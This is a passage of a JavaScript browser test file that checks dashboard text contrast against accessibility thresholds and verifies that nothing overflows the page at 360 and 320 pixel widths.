      const s = getComputedStyle(el, pseudo), [a, b] = [light(rgb(s.color)), light(behind(el))], ratio = (Math.max(a, b) + 0.05) / (Math.min(a, b) + 0.05), size = parseFloat(s.fontSize);
      if (size && ratio < (size >= 24 ? 3 : 4.5)) pale.add(`${el.localName}${el.className ? `.${el.className}` : ''}${pseudo ?? ''}: ${ratio.toFixed(2)} “${words.trim().slice(0, 30)}”`);
    };
    for (const el of document.querySelectorAll('body *')) {
      if (!el.checkVisibility() || el.disabled || el.closest('#toast, script, template')) continue;
      if ([...el.childNodes].some((n) => n.nodeType === 3 && n.textContent.trim())) look(el, undefined, el.textContent);
      if (el.placeholder) look(el, '::placeholder', el.placeholder);
      for (const pseudo of ['::before', '::after']) { const said = getComputedStyle(el, pseudo).content; if (!/^(none|normal|"")$/.test(said)) look(el, pseudo, said); }
    }
    return [...pale];
  }), []);
  clean(page);
  await page.close();
});

for (const width of [360, 320]) it(`dashboard: in a window that is ${width} px wide nothing is cut off`, async (chrome) => {
  const page = await everything(chrome, { viewport: { width, height: 740 } });
  assert.deepEqual(await page.evaluate(() => [...document.querySelectorAll('body *')].filter((el) => {
    const { left, right, width: wide } = el.getBoundingClientRect();
    return wide && el.checkVisibility() && !el.closest('#toast') && (right > innerWidth + 1 || left < -1);
  }).map((el) => `${el.closest('section')?.id ?? ''} ${el.localName}.${el.className} ${Math.round(el.getBoundingClientRect().right)}`).slice(0, 30)), []);
  assert.equal(await page.evaluate(() => document.documentElement.scrollWidth), width);
  clean(page);
  await page.close();
});

lanes('screens', TESTS.map(({ name, fn }) => ({ name, run: fn })));
